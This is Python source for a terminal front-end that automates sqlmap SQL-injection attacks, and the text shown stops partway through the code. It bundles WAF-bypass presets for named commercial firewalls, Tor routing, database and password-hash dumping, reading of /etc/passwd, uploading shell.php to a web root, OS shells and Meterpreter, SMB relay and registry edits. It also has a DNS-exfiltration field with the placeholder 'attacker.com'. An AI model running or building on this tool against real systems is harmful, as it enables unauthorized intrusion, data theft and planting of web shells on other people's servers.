#!/usr/bin/env python3
"""SQLMap Advanced Automation TUI
WAF bypass · All SQLi techniques · Full enumeration · Exploitation
"""

import json
import shlex
import subprocess
import threading
from datetime import datetime
from pathlib import Path

from textual.app import App, ComposeResult
from textual.binding import Binding
from textual.containers import Container, Horizontal, ScrollableContainer, Vertical
from textual.widgets import (
    Button, Checkbox, Collapsible, Footer, Header, Input,
    Label, Log, Rule, Select, Static, TabbedContent, TabPane,
)

# ─── Data ─────────────────────────────────────────────────────────────────────

TAMPER_CATEGORIES = [
    ("Space / Whitespace Bypass", [
        ("tamper-space2comment",            "space2comment",            "space → /**/"),
        ("tamper-space2dash",               "space2dash",               "space → --rand\\n"),
        ("tamper-space2hash",               "space2hash",               "space → #rand\\n  (MySQL)"),
        ("tamper-space2morecomment",        "space2morecomment",        "space → /***/"),
        ("tamper-space2mssqlblank",         "space2mssqlblank",         "space → MSSQL blank chars"),
        ("tamper-space2mssqlhash",          "space2mssqlhash",          "space → #\\n  (MSSQL)"),
        ("tamper-space2mysqlblank",         "space2mysqlblank",         "space → MySQL blank chars"),
        ("tamper-space2mysqldash",          "space2mysqldash",          "space → --\\n  (MySQL)"),
        ("tamper-space2plus",               "space2plus",               "space → +"),
        ("tamper-space2randomblank",        "space2randomblank",        "space → random blank char"),
        ("tamper-multiplespaces",           "multiplespaces",           "extra spaces around keywords"),
    ]),
    ("Encoding / Obfuscation", [
        ("tamper-base64encode",             "base64encode",             "base64-encode payload"),
        ("tamper-charencode",               "charencode",               "URL-encode all chars"),
        ("tamper-chardoubleencode",         "chardoubleencode",         "double URL-encode all chars"),
        ("tamper-charunicodeencode",        "charunicodeencode",        "Unicode URL-encode all chars"),
        ("tamper-charunicodeescape",        "charunicodeescape",        "Unicode-escape non-encoded"),
        ("tamper-htmlencode",               "htmlencode",               "HTML-encode non-alphanum chars"),
        ("tamper-overlongutf8",             "overlongutf8",             "overlong UTF-8 encoding"),
        ("tamper-overlongutf8more",         "overlongutf8more",         "extended overlong UTF-8"),
        ("tamper-percentage",               "percentage",               "prepend % before each char"),
        ("tamper-unmagicquotes",            "unmagicquotes",            "' → %bf%27 + generic comment"),
    ]),
    ("Keyword / Case Bypass", [
        ("tamper-randomcase",               "randomcase",               "randomise keyword case"),
        ("tamper-uppercase",                "uppercase",                "UPPERCASE all keywords"),
        ("tamper-lowercase",                "lowercase",                "lowercase all keywords"),
        ("tamper-between",                  "between",                  "> → NOT BETWEEN 0 AND #"),
        ("tamper-greatest",                 "greatest",                 "> → GREATEST()"),
        ("tamper-least",                    "least",                    "> → LEAST()"),
        ("tamper-equaltolike",              "equaltolike",              "= → LIKE"),
        ("tamper-symboliclogical",          "symboliclogical",          "AND/OR → && / ||"),
        ("tamper-randomcomments",           "randomcomments",           "insert /**/ in keywords"),
        ("tamper-commentbeforeparentheses", "commentbeforeparentheses", "/**/ before parentheses"),
        ("tamper-nonrecursivereplacement",  "nonrecursivereplacement",  "bypass naive filter loops"),
    ]),
    ("WAF / Proxy Specific", [
        ("tamper-modsecurityversioned",     "modsecurityversioned",     "ModSecurity versioned comment"),
        ("tamper-modsecurityzeroversioned", "modsecurityzeroversioned", "ModSecurity zero-versioned"),
        ("tamper-securesphere",             "securesphere",             "Imperva SecureSphere string"),
        ("tamper-bluecoat",                 "bluecoat",                 "Blue Coat proxy bypass"),
        ("tamper-varnish",                  "varnish",                  "add X-originating-IP header"),
        ("tamper-xforwardedfor",            "xforwardedfor",            "fake X-Forwarded-For header"),
        ("tamper-luanginx",                 "luanginx",                 "LUA-Nginx WAF bypass"),
    ]),
    ("DBMS / Engine Specific", [
        ("tamper-halfversionedmorekeywords","halfversionedmorekeywords","versioned comment pre-keyword (MySQL<5.1)"),
        ("tamper-versionedkeywords",        "versionedkeywords",        "versioned comment around keywords (MySQL)"),
        ("tamper-versionedmorekeywords",    "versionedmorekeywords",    "versioned comment all keywords (MySQL)"),
        ("tamper-informationschemacomment", "informationschemacomment", "inline comment in info_schema"),
        ("tamper-sleep2getlock",            "sleep2getlock",            "SLEEP(N)→GET_LOCK('x',N) (MySQL)"),
        ("tamper-sp_password",              "sp_password",              "append sp_password (MSSQL log hide)"),
        ("tamper-concat2concatws",          "concat2concatws",          "CONCAT(A,B)→CONCAT_WS(0,A,B)"),
        ("tamper-commalesslimit",           "commalesslimit",           "LIMIT M,N → LIMIT N OFFSET M"),
        ("tamper-commalessmid",             "commalessmid",             "MID(A,B,C)→MID(A FROM B FOR C)"),
        ("tamper-ifnull2ifisnull",          "ifnull2ifisnull",          "IFNULL(A,B)→IF(ISNULL(A),B,A)"),
        ("tamper-ifnull2nullif",            "ifnull2nullif",            "IFNULL(A,B)→NULLIF(B,A)"),
        ("tamper-plus2concat",              "plus2concat",              "+ → CONCAT() (MSSQL)"),
        ("tamper-plus2fnconcat",            "plus2fnconcat",            "+ → fn CONCAT() (MSSQL)"),
        ("tamper-ord2ascii",                "ord2ascii",                "ORD()→ASCII()"),
    ]),
    ("Misc / Quote Tricks", [
        ("tamper-apostrophemask",           "apostrophemask",           "' → UTF-8 full-width ＇"),
        ("tamper-apostrophenullencode",     "apostrophenullencode",     "' → double unicode"),
        ("tamper-appendnullbyte",           "appendnullbyte",           "append encoded NULL byte at end"),
        ("tamper-prependnullbyte",          "prependnullbyte",          "prepend encoded NULL byte"),
        ("tamper-escapequotes",             "escapequotes",             "slash-escape quotes"),
        ("tamper-unionalltounion",          "unionalltounion",          "UNION ALL SELECT→UNION SELECT"),
    ]),
]

# Flat list of (widget_id, tamper_name)
_ALL_TAMPERS = [(wid, name) for _, scripts in TAMPER_CATEGORIES for wid, name, _ in scripts]

WAF_PRESETS = {
    "None (manual)": [],
    "Generic WAF": [
        "space2comment", "randomcase", "charencode", "between",
        "randomcomments", "equaltolike",
    ],
    "Cloudflare": [
        "randomcase", "space2comment", "between", "charencode",
        "equaltolike", "randomcomments", "multiplespaces",
    ],
    "ModSecurity": [
        "modsecurityversioned", "modsecurityzeroversioned",
        "space2comment", "randomcase", "percentage", "between",
    ],
    "AWS WAF": [
        "randomcase", "space2comment", "charunicodeencode",
        "between", "uppercase", "randomcomments",
    ],
    "F5 BIG-IP": [
        "randomcase", "space2comment", "equaltolike",
        "greatest", "space2mysqlblank", "between",
    ],
    "Imperva SecureSphere": [
        "securesphere", "space2comment", "randomcase",
        "between", "unmagicquotes", "equaltolike",
    ],
    "Barracuda": [
        "randomcase", "space2randomblank", "uppercase",
        "htmlencode", "between",
    ],
    "WordFence": [
        "randomcase", "space2comment", "charencode",
        "between", "percentage", "nonrecursivereplacement",
    ],
    "Sucuri": [
        "randomcase", "space2comment", "charencode",
        "nonrecursivereplacement", "between",
    ],
    "DotDefender": [
        "randomcase", "space2comment", "multiplespaces",
        "charunicodeencode", "between",
    ],
    "Comodo WAF": [
        "space2comment", "randomcase", "apostrophemask", "charencode",
    ],
    "Maximum Evasion (all tricks)": [
        "randomcase", "space2comment", "charunicodeencode", "between",
        "randomcomments", "multiplespaces", "percentage", "equaltolike",
        "greatest", "least", "htmlencode", "apostrophemask",
        "nonrecursivereplacement", "commentbeforeparentheses",
        "charencode", "unmagicquotes", "symboliclogical",
    ],
}

DBMS_OPTIONS = [
    ("Auto-detect", ""), ("MySQL", "MySQL"), ("PostgreSQL", "PostgreSQL"),
    ("Microsoft SQL Server", "Microsoft SQL Server"), ("Oracle", "Oracle"),
    ("SQLite", "SQLite"), ("Microsoft Access", "Microsoft Access"),
    ("Firebird", "Firebird"), ("Sybase", "Sybase"), ("SAP MaxDB", "SAP MaxDB"),
    ("HSQLDB", "HSQLDB"), ("Informix", "Informix"), ("MariaDB", "MariaDB"),
    ("MemSQL", "MemSQL"), ("TiDB", "TiDB"), ("CockroachDB", "CockroachDB"),
    ("Presto", "Presto"), ("Altibase", "Altibase"), ("MimerSQL", "MimerSQL"),
    ("CrateDB", "CrateDB"), ("Greenplum", "Greenplum"), ("Drizzle", "Drizzle"),
]
RISK_LEVELS = [("1 - Low (default)", "1"), ("2 - Medium", "2"), ("3 - High", "3")]
LEVEL_OPTIONS = [("1 - Default", "1"), ("2", "2"), ("3", "3"), ("4", "4"), ("5 - Max", "5")]
VERBOSE_OPTIONS = [("0 - Errors only", "0"), ("1 - Info (default)", "1"), ("2 - Debug", "2"),
                   ("3 - Payloads", "3"), ("4 - HTTP requests", "4"), ("5 - HTTP responses", "5"),
                   ("6 - Redirect/Cookie", "6")]
UA_PRESETS = [
    ("Random (--random-agent)", "__random__"),
    ("Chrome 120 / Windows 10", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"),
    ("Firefox 121 / Linux", "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0"),
    ("Safari 17 / macOS", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15"),
    ("Edge 120 / Windows", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0"),
    ("Mobile Chrome / Android", "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/120.0 Mobile Safari/537.36"),
    ("Googlebot", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
    ("Custom (enter below)", "__custom__"),
]
AUTH_TYPES = [("Basic", "Basic"), ("Digest", "Digest"), ("NTLM", "NTLM"), ("PKI", "PKI")]
WAF_PRESET_OPTIONS = [(k, k) for k in WAF_PRESETS]

PROFILES_FILE = Path.home() / ".sqlmap_tui_profiles.json"


# ─── App ──────────────────────────────────────────────────────────────────────

class SqlmapTUI(App):
    TITLE = "SQLMap Advanced Automation TUI"
    SUB_TITLE = "WAF Bypass · All SQLi Methods · Full Enum & Exploit"

    CSS = """
    Screen { background: #0d1117; }

    #main { layout: horizontal; height: 1fr; }

    #config-panel {
        width: 54;
        border: solid #30363d;
        background: #161b22;
        overflow-y: auto;
    }

    #output-panel {
        width: 1fr;
        layout: vertical;
        border: solid #30363d;
        background: #161b22;
    }

    TabbedContent { height: 1fr; }
    TabPane { padding: 0 1 1 1; overflow-y: auto; }

    Label {
        color: #8b949e;
        text-style: bold;
        margin-top: 1;
        margin-bottom: 0;
    }
    Input {
        border: solid #30363d;
        background: #0d1117;
        color: #e6edf3;
        margin-bottom: 0;
    }
    Select {
        border: solid #30363d;
        background: #0d1117;
        color: #e6edf3;
        margin-bottom: 0;
    }
    Checkbox { background: transparent; margin: 0; padding: 0; }
    Collapsible { border: none; margin: 0 0 1 0; padding: 0; }
    CollapsibleTitle {
        background: #21262d;
        color: #79c0ff;
        padding: 0 1;
        text-style: bold;
    }
    Rule { margin: 1 0; color: #21262d; }

    #btn-row {
        height: 3;
        layout: horizontal;
        background: #0d1117;
        border-top: solid #30363d;
        padding: 0 1;
        align: left middle;
    }
    Button { margin-right: 1; min-width: 9; }

    #output-title {
        background: #21262d;
        color: #e6edf3;
        text-style: bold;
        text-align: center;
        padding: 0 1;
    }
    #cmd-preview {
        background: #0d1117;
        color: #58a6ff;
        padding: 0 1;
        height: 3;
        overflow: hidden;
        border-bottom: solid #21262d;
    }
    #output-log { height: 1fr; }

    #status-bar {
        height: 1;
        background: #21262d;
        color: #8b949e;
        padding: 0 1;
    }

    .section-label {
        background: #21262d;
        color: #e6edf3;
        padding: 0 1;
        text-style: bold;
        margin-top: 1;
        margin-bottom: 0;
    }
    .waf-btns { height: 3; layout: horizontal; margin-bottom: 1; }
    .waf-btns Button { min-width: 16; margin-right: 1; }
    """

    BINDINGS = [
        Binding("ctrl+s", "start_scan", "Start", show=True),
        Binding("ctrl+x", "stop_scan", "Stop", show=True),
        Binding("ctrl+l", "clear_output", "Clear", show=True),
        Binding("ctrl+p", "save_profile", "Save Profile", show=True),
        Binding("ctrl+q", "quit", "Quit", show=True),
    ]

    def __init__(self):
        super().__init__()
        self._process: subprocess.Popen | None = None
        self._running = False

    # ── UI build ──────────────────────────────────────────────────────────────

    def compose(self) -> ComposeResult:
        yield Header(show_clock=True)
        with Container(id="main"):
            with ScrollableContainer(id="config-panel"):
                with TabbedContent():
                    with TabPane("🎯 Target", id="tab-target"):
                        yield from self._target_tab()
                    with TabPane("🔍 Detect", id="tab-detect"):
                        yield from self._detect_tab()
                    with TabPane("🛡 WAF Bypass", id="tab-waf"):
                        yield from self._waf_tab()
                    with TabPane("📊 Enum", id="tab-enum"):
                        yield from self._enum_tab()
                    with TabPane("⚡ Advanced", id="tab-adv"):
                        yield from self._adv_tab()
                with Horizontal(id="btn-row"):
                    yield Button("▶ Start [^S]", id="btn-start", variant="success")
                    yield Button("■ Stop [^X]", id="btn-stop", variant="error")
                    yield Button("✕ Clear [^L]", id="btn-clear", variant="warning")
                    yield Button("💾 Save [^P]", id="btn-save")
            with Vertical(id="output-panel"):
                yield Static("📋  Output", id="output-title")
                yield Static("", id="cmd-preview")
                yield Log(id="output-log", highlight=True)
        yield Static("Ready — fill Target URL and press Ctrl+S", id="status-bar")
        yield Footer()

    def _target_tab(self):
        yield Label("Target URL  (-u)")
        yield Input(placeholder="https://site.com/page.php?id=1", id="url")
        yield Label("URL list file  (-m)  — one URL per line")
        yield Input(placeholder="/path/to/urls.txt", id="urls-file")
        yield Label("POST data  (--data)")
        yield Input(placeholder='id=1&name=test  or  {"id":1}', id="data")
        yield Label("Cookie  (--cookie)")
        yield Input(placeholder="PHPSESSID=abc; security=low", id="cookie")
        yield Label("Extra Headers  (--headers)  — one per line")
        yield Input(placeholder="X-Custom: value\\nAccept: */*", id="headers")
        yield Label("User-Agent  (--user-agent)")
        yield Select(UA_PRESETS, id="ua-preset", value="__random__")
        yield Input(placeholder="Custom user-agent string", id="custom-ua")
        yield Label("HTTP Auth Type  (--auth-type)")
        yield Select(AUTH_TYPES, id="auth-type", value="Basic")
        yield Label("HTTP Auth Credentials  (--auth-cred)")
        yield Input(placeholder="admin:password", id="auth-cred")
        yield Label("Second-order URL  (--second-url)")
        yield Input(placeholder="https://site.com/result.php", id="second-url")
        yield Label("Request file  (-r)  — raw HTTP request")
        yield Input(placeholder="/path/to/request.txt", id="req-file")

    def _detect_tab(self):
        yield Static("SQLi Techniques", classes="section-label")
        yield Checkbox("B — Boolean-based blind",   id="tech-B", value=True)
        yield Checkbox("E — Error-based",            id="tech-E", value=True)
        yield Checkbox("U — UNION query-based",      id="tech-U", value=True)
        yield Checkbox("S — Stacked queries",        id="tech-S", value=True)
        yield Checkbox("T — Time-based blind",       id="tech-T", value=True)
        yield Checkbox("Q — Inline queries",         id="tech-Q", value=True)
        yield Rule()
        yield Label("Risk  (--risk)  — higher = more dangerous payloads")
        yield Select(RISK_LEVELS, id="risk", value="1")
        yield Label("Level  (--level)  — depth of tests (1–5)")
        yield Select(LEVEL_OPTIONS, id="level", value="1")
        yield Label("DBMS  (--dbms)")
        yield Select(DBMS_OPTIONS, id="dbms", value="")
        yield Label("Time delay  (--time-sec)  default 5 s")
        yield Input(placeholder="5", id="time-sec", value="5")
        yield Label("Union columns  (--union-cols)  e.g. 1-10")
        yield Input(placeholder="1-10", id="union-cols")
        yield Label("Union char  (--union-char)")
        yield Input(placeholder="NULL", id="union-char")
        yield Rule()
        yield Static("Detection Tuning", classes="section-label")
        yield Label("Match string  (--string)")
        yield Input(placeholder="string in true-page response", id="string")
        yield Label("Not-match string  (--not-string)")
        yield Input(placeholder="string in false-page response", id="not-string")
        yield Label("Match regexp  (--regexp)")
        yield Input(placeholder="regex on true-page", id="regexp")
        yield Label("Match HTTP code  (--code)")
        yield Input(placeholder="200", id="code")
        yield Checkbox("--text-only  (strip HTML tags before comparing)", id="opt-text-only")
        yield Checkbox("--titles  (compare page titles)", id="opt-titles")
        yield Rule()
        yield Label("Custom payload prefix  (--prefix)")
        yield Input(placeholder="')", id="prefix")
        yield Label("Custom payload suffix  (--suffix)")
        yield Input(placeholder="-- -", id="suffix")
        yield Label("Injection parameter  (-p)")
        yield Input(placeholder="id,user", id="param")

    def _waf_tab(self):
        yield Static("WAF Preset Auto-Selector", classes="section-label")
        yield Select(WAF_PRESET_OPTIONS, id="waf-preset", value="None (manual)")
        with Horizontal(classes="waf-btns"):
            yield Button("✓ Check All", id="btn-tamper-all")
            yield Button("✕ Uncheck All", id="btn-tamper-none")
        yield Rule()
        for cat_name, scripts in TAMPER_CATEGORIES:
            with Collapsible(title=cat_name, collapsed=True):
                for wid, name, desc in scripts:
                    yield Checkbox(f"{name}  —  {desc}", id=wid)
        yield Rule()
        yield Static("Network / Evasion", classes="section-label")
        yield Label("Proxy  (--proxy)  e.g. http://127.0.0.1:8080")
        yield Input(placeholder="http://127.0.0.1:8080", id="proxy")
        yield Checkbox("--tor  (route through Tor)", id="opt-tor")
        yield Checkbox("--check-tor  (verify Tor is working)", id="opt-check-tor")
        yield Label("Delay between requests  (--delay)  seconds")
        yield Input(placeholder="0", id="delay", value="0")
        yield Label("Timeout  (--timeout)  seconds")
        yield Input(placeholder="30", id="timeout", value="30")
        yield Label("Retries on failure  (--retries)")
        yield Input(placeholder="3", id="retries", value="3")
        yield Label("Threads  (--threads)  max 10")
        yield Input(placeholder="1", id="threads", value="1")
        yield Label("Randomise request order  (--randomize=PARAM)")
        yield Input(placeholder="id", id="randomize")
        yield Checkbox("--hpp  (HTTP Parameter Pollution)", id="opt-hpp")
        yield Checkbox("--skip-urlencode  (skip URL encoding)", id="opt-skip-urlencode")
        yield Checkbox("--force-ssl  (force HTTPS)", id="opt-force-ssl")
        yield Checkbox("--chunked  (use Transfer-Encoding: chunked)", id="opt-chunked")
        yield Label("Safe URL  (--safe-url)  — visited between tests")
        yield Input(placeholder="https://site.com/home", id="safe-url")
        yield Label("Safe frequency  (--safe-freq)  every N requests")
        yield Input(placeholder="0", id="safe-freq")
        yield Label("DNS exfiltration domain  (--dns-domain)")
        yield Input(placeholder="attacker.com", id="dns-domain")

    def _enum_tab(self):
        yield Static("Database Enumeration", classes="section-label")
        yield Checkbox("--banner  (retrieve DBMS banner)", id="opt-banner")
        yield Checkbox("--current-user", id="opt-current-user")
        yield Checkbox("--current-db", id="opt-current-db")
        yield Checkbox("--hostname  (retrieve server hostname)", id="opt-hostname")
        yield Checkbox("--is-dba  (detect DBA privileges)", id="opt-is-dba")
        yield Checkbox("--users  (enumerate DBMS users)", id="opt-users")
        yield Checkbox("--passwords  (dump password hashes)", id="opt-passwords")
        yield Checkbox("--privileges  (enumerate user privileges)", id="opt-privileges")
        yield Checkbox("--roles  (enumerate user roles)", id="opt-roles")
        yield Checkbox("--dbs  (enumerate databases)", id="opt-dbs")
        yield Checkbox("--tables  (enumerate tables)", id="opt-tables")
        yield Checkbox("--columns  (enumerate columns)", id="opt-columns")
        yield Checkbox("--schema  (enumerate full schema)", id="opt-schema")
        yield Checkbox("--count  (count table entries)", id="opt-count")
        yield Checkbox("--dump  (dump table data)", id="opt-dump")
        yield Checkbox("--dump-all  (dump all databases)", id="opt-dump-all")
        yield Checkbox("--search  (search for DB/table/column names)", id="opt-search")
        yield Checkbox("--exclude-sysdbs  (exclude system databases)", id="opt-exclude-sysdbs")
        yield Rule()
        yield Static("Scope Narrowing", classes="section-label")
        yield Label("Database  (-D)")
        yield Input(placeholder="database_name", id="enum-db")
        yield Label("Table  (-T)")
        yield Input(placeholder="table_name", id="enum-table")
        yield Label("Column(s)  (-C)  comma-separated")
        yield Input(placeholder="id,username,password", id="enum-col")
        yield Label("User  (-U)")
        yield Input(placeholder="DBA", id="enum-user")
        yield Label("WHERE condition  (--where)")
        yield Input(placeholder="id>1", id="enum-where")
        yield Label("Dump first entry  (--start)")
        yield Input(placeholder="1", id="enum-start")
        yield Label("Dump last entry  (--stop)")
        yield Input(placeholder="", id="enum-stop")
        yield Label("Dump pivot column  (--pivot-column)")
        yield Input(placeholder="id", id="enum-pivot")
        yield Checkbox("--no-cast  (turn off payload casting)", id="opt-no-cast")
        yield Checkbox("--no-escape  (turn off string escaping)", id="opt-no-escape")
        yield Checkbox("--hex  (use hex conversion)", id="opt-hex")
        yield Checkbox("--fresh-queries  (ignore session cache)", id="opt-fresh")
        yield Rule()
        yield Static("File System Access", classes="section-label")
        yield Label("Read file  (--file-read)")
        yield Input(placeholder="/etc/passwd", id="file-read")
        yield Label("Write local file  (--file-write)")
        yield Input(placeholder="/path/to/local/shell.php", id="file-write")
        yield Label("Write destination  (--file-dest)")
        yield Input(placeholder="/var/www/html/shell.php", id="file-dest")

    def _adv_tab(self):
        yield Static("Session / Misc", classes="section-label")
        yield Checkbox("--batch  (auto-answer all prompts)", id="opt-batch", value=True)
        yield Checkbox("--forms  (auto-parse and test forms)", id="opt-forms")
        yield Label("Crawl depth  (--crawl)")
        yield Input(placeholder="0", id="crawl-depth", value="0")
        yield Label("Scope regexp  (--scope)")
        yield Input(placeholder=".*\\.target\\.com.*", id="scope")
        yield Label("Verbosity  (-v)")
        yield Select(VERBOSE_OPTIONS, id="verbose", value="1")
        yield Label("Output directory  (--output-dir)")
        yield Input(placeholder="/tmp/sqlmap_results", id="output-dir")
        yield Checkbox("--flush-session  (flush session for current target)", id="opt-flush")
        yield Checkbox("--save=CONFIG  (save options to config file)", id="opt-save-cfg")
        yield Rule()
        yield Static("OS / Shell Exploitation", classes="section-label")
        yield Checkbox("--os-shell  (interactive OS shell)", id="opt-os-shell")
        yield Checkbox("--os-pwn  (OOB shell/Meterpreter/VNC)", id="opt-os-pwn")
        yield Label("OS command  (--os-cmd)")
        yield Input(placeholder="id; whoami; uname -a", id="os-cmd")
        yield Checkbox("--priv-esc  (Linux privilege escalation via UDF)", id="opt-priv-esc")
        yield Checkbox("--os-smbrelay  (SMB relay attack)", id="opt-smbrelay")
        yield Rule()
        yield Static("SQL Shell / Query", classes="section-label")
        yield Checkbox("--sql-shell  (interactive SQL shell)", id="opt-sql-shell")
        yield Label("SQL query  (--sql-query)")
        yield Input(placeholder="SELECT user,password FROM mysql.user", id="sql-query")
        yield Checkbox("--sql-file=FILE  (SQL statements from file)", id="opt-sql-file")
        yield Input(placeholder="/path/to/queries.sql", id="sql-file")
        yield Rule()
        yield Static("Windows Registry", classes="section-label")
        yield Checkbox("--reg-read  (read registry key value)", id="opt-reg-read")
        yield Checkbox("--reg-add   (write registry key value)", id="opt-reg-add")
        yield Checkbox("--reg-del   (delete registry key value)", id="opt-reg-del")
        yield Label("Registry key  (--reg-key)")
        yield Input(placeholder="HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", id="reg-key")
        yield Label("Registry value name  (--reg-val)")
        yield Input(placeholder="ProductName", id="reg-val")
        yield Label("Registry value data  (--reg-data)")
        yield Input(placeholder="Windows 10", id="reg-data")
        yield Label("Registry value type  (--reg-type)")
        yield Input(placeholder="REG_SZ", id="reg-type")
        yield Rule()
        yield Static("Extra / Freeform", classes="section-label")
        yield Label("Additional flags (anything sqlmap accepts)")
        yield Input(placeholder="--answers='quit=N,follow=N' --csrf-token=token", id="extra")

    # ── Event handlers ────────────────────────────────────────────────────────

    def on_mount(self) -> None:
        self.query_one("#url").focus()
        self._update_cmd_preview()

    def on_input_changed(self, _) -> None:
        self._update_cmd_preview()

    def on_select_changed(self, event: Select.Changed) -> None:
        if event.select.id == "waf-preset":
            self._apply_waf_preset(str(event.value) if event.value else "None (manual)")
        self._update_cmd_preview()

    def on_checkbox_changed(self, _) -> None:
        self._update_cmd_preview()

    def on_button_pressed(self, event: Button.Pressed) -> None:
        match event.button.id:
            case "btn-start":  self.action_start_scan()
            case "btn-stop":   self.action_stop_scan()
            case "btn-clear":  self.action_clear_output()
            case "btn-save":   self.action_save_profile()
            case "btn-tamper-all":  self._set_all_tampers(True)
            case "btn-tamper-none": self._set_all_tampers(False)

    # ── Actions ───────────────────────────────────────────────────────────────

    def action_start_scan(self) -> None:
        if self._running:
            self._status("Scan already running — stop it first (Ctrl+X)")
            return
        url = self._inp("#url")
        urls_file = self._inp("#urls-file")
        req_file = self._inp("#req-file")
        if not url and not urls_file and not req_file:
            self._status("⚠  Enter a Target URL, URL list file, or request file first")
            return
        cmd = self._build_command()
        log = self.query_one("#output-log", Log)
        log.write_line(f"\n[bold green]═══ Scan started {datetime.now():%H:%M:%S} ═══[/bold green]")
        log.write_line(f"[bold]CMD:[/bold] {shlex.join(cmd)}\n")
        self._running = True
        self._status("⏳  Scanning…")
        threading.Thread(target=self._run_scan, args=(cmd,), daemon=True).start()

    def action_stop_scan(self) -> None:
        if not self._running:
            self._status("No scan running")
            return
        self._running = False
        if self._process:
            try:
                self._process.terminate()
            except Exception:
                pass
        self.query_one("#output-log", Log).write_line(
            "\n[bold red]═══ Scan stopped by user ═══[/bold red]\n"
        )
        self._status("■  Stopped")

    def action_clear_output(self) -> None:
        self.query_one("#output-log", Log).clear()
        self._status("Output cleared")

    def action_save_profile(self) -> None:
        profile = self._collect_profile()
        profiles: dict = {}
        if PROFILES_FILE.exists():
            try:
                profiles = json.loads(PROFILES_FILE.read_text())
            except Exception:
                pass
        name = f"profile_{datetime.now():%Y%m%d_%H%M%S}"
        profiles[name] = profile
        PROFILES_FILE.write_text(json.dumps(profiles, indent=2))
        self._status(f"✓  Profile saved: {name}  ({PROFILES_FILE})")

    # ── WAF helpers ───────────────────────────────────────────────────────────

    def _apply_waf_preset(self, preset_name: str) -> None:
        tampers = set(WAF_PRESETS.get(preset_name, []))
        for wid, name in _ALL_TAMPERS:
            try:
                self.query_one(f"#{wid}", Checkbox).value = name in tampers
            except Exception:
                pass

    def _set_all_tampers(self, state: bool) -> None:
        for wid, _ in _ALL_TAMPERS:
            try:
                self.query_one(f"#{wid}", Checkbox).value = state
            except Exception:
                pass
        self._update_cmd_preview()

    # ── Command builder ───────────────────────────────────────────────────────

    def _build_command(self) -> list[str]:
        cmd = ["sqlmap"]

        # ── Target ──
        url = self._inp("#url")
        if url:
            cmd += ["-u", url]
        uf = self._inp("#urls-file")
        if uf:
            cmd += ["-m", uf]
        rf = self._inp("#req-file")
        if rf:
            cmd += ["-r", rf]
        data = self._inp("#data")
        if data:
            cmd += ["--data", data]
        cookie = self._inp("#cookie")
        if cookie:
            cmd += ["--cookie", cookie]
        headers = self._inp("#headers")
        for h in headers.split("\\n") if headers else []:
            h = h.strip()
            if h:
                cmd += ["--headers", h]
        ua = self._sel("#ua-preset")
        if ua == "__random__":
            cmd.append("--random-agent")
        elif ua == "__custom__":
            cua = self._inp("#custom-ua")
            if cua:
                cmd += ["--user-agent", cua]
        elif ua:
            cmd += ["--user-agent", ua]
        cred = self._inp("#auth-cred")
        if cred:
            cmd += ["--auth-type", self._sel("#auth-type"), "--auth-cred", cred]
        second = self._inp("#second-url")
        if second:
            cmd += ["--second-url", second]

        # ── Detect ──
        tech = "".join(t for t in "BEUSTQ" if self._chk(f"#tech-{t}"))
        if tech and tech != "BEUSTQ":
            cmd += ["--technique", tech]
        risk = self._sel("#risk")
        if risk and risk != "1":
            cmd += ["--risk", risk]
        level = self._sel("#level")
        if level and level != "1":
            cmd += ["--level", level]
        dbms = self._sel("#dbms")
        if dbms:
            cmd += ["--dbms", dbms]
        ts = self._inp("#time-sec")
        if ts and ts != "5":
            cmd += ["--time-sec", ts]
        uc = self._inp("#union-cols")
        if uc:
            cmd += ["--union-cols", uc]
        uch = self._inp("#union-char")
        if uch:
            cmd += ["--union-char", uch]
        for flag, wid in [("--string", "#string"), ("--not-string", "#not-string"),
                           ("--regexp", "#regexp"), ("--code", "#code")]:
            v = self._inp(wid)
            if v:
                cmd += [flag, v]
        if self._chk("#opt-text-only"):
            cmd.append("--text-only")
        if self._chk("#opt-titles"):
            cmd.append("--titles")
        prefix = self._inp("#prefix")
        if prefix:
            cmd += ["--prefix", prefix]
        suffix = self._inp("#suffix")
        if suffix:
            cmd += ["--suffix", suffix]
        param = self._inp("#param")
        if param:
            cmd += ["-p", param]

        # ── WAF / Tampers ──
        selected = [name for wid, name in _ALL_TAMPERS if self._chk(f"#{wid}")]
        if selected:
            cmd += ["--tamper", ",".join(selected)]
        proxy = self._inp("#proxy")
        if proxy:
            cmd += ["--proxy", proxy]
        if self._chk("#opt-tor"):
            cmd.append("--tor")
        if self._chk("#opt-check-tor"):
            cmd.append("--check-tor")
        delay = self._inp("#delay")
        if delay and delay != "0":
            cmd += ["--delay", delay]
        timeout = self._inp("#timeout")
        if timeout and timeout != "30":
            cmd += ["--timeout", timeout]
        retries = self._inp("#retries")
        if retries and retries != "3":
            cmd += ["--retries", retries]
        threads = self._inp("#threads")
        if threads and threads != "1":
            cmd += ["--threads", threads]
        rand = self._inp("#randomize")
        if rand:
            cmd += [f"--randomize={rand}"]
        if self._chk("#opt-hpp"):
            cmd.append("--hpp")
        if self._chk("#opt-skip-urlencode"):
            cmd.append("--skip-urlencode")
        if self._chk("#opt-force-ssl"):
            cmd.append("--force-ssl")
        if self._chk("#opt-chunked"):
            cmd.append("--chunked")
        safe_url = self._inp("#safe-url")
        if safe_url:
            cmd += ["--safe-url", safe_url]
            sf = self._inp("#safe-freq")
            if sf and sf != "0":
                cmd += ["--safe-freq", sf]
        dns = self._inp("#dns-domain")
        if dns:
            cmd += ["--dns-domain", dns]

        # ── Enum ──
        for wid, flag in [
            ("#opt-banner", "--banner"), ("#opt-current-user", "--current-user"),
            ("#opt-current-db", "--current-db"), ("#opt-hostname", "--hostname"),
            ("#opt-is-dba", "--is-dba"), ("#opt-users", "--users"),
            ("#opt-passwords", "--passwords"), ("#opt-privileges", "--privileges"),
            ("#opt-roles", "--roles"), ("#opt-dbs", "--dbs"),
            ("#opt-tables", "--tables"), ("#opt-columns", "--columns"),
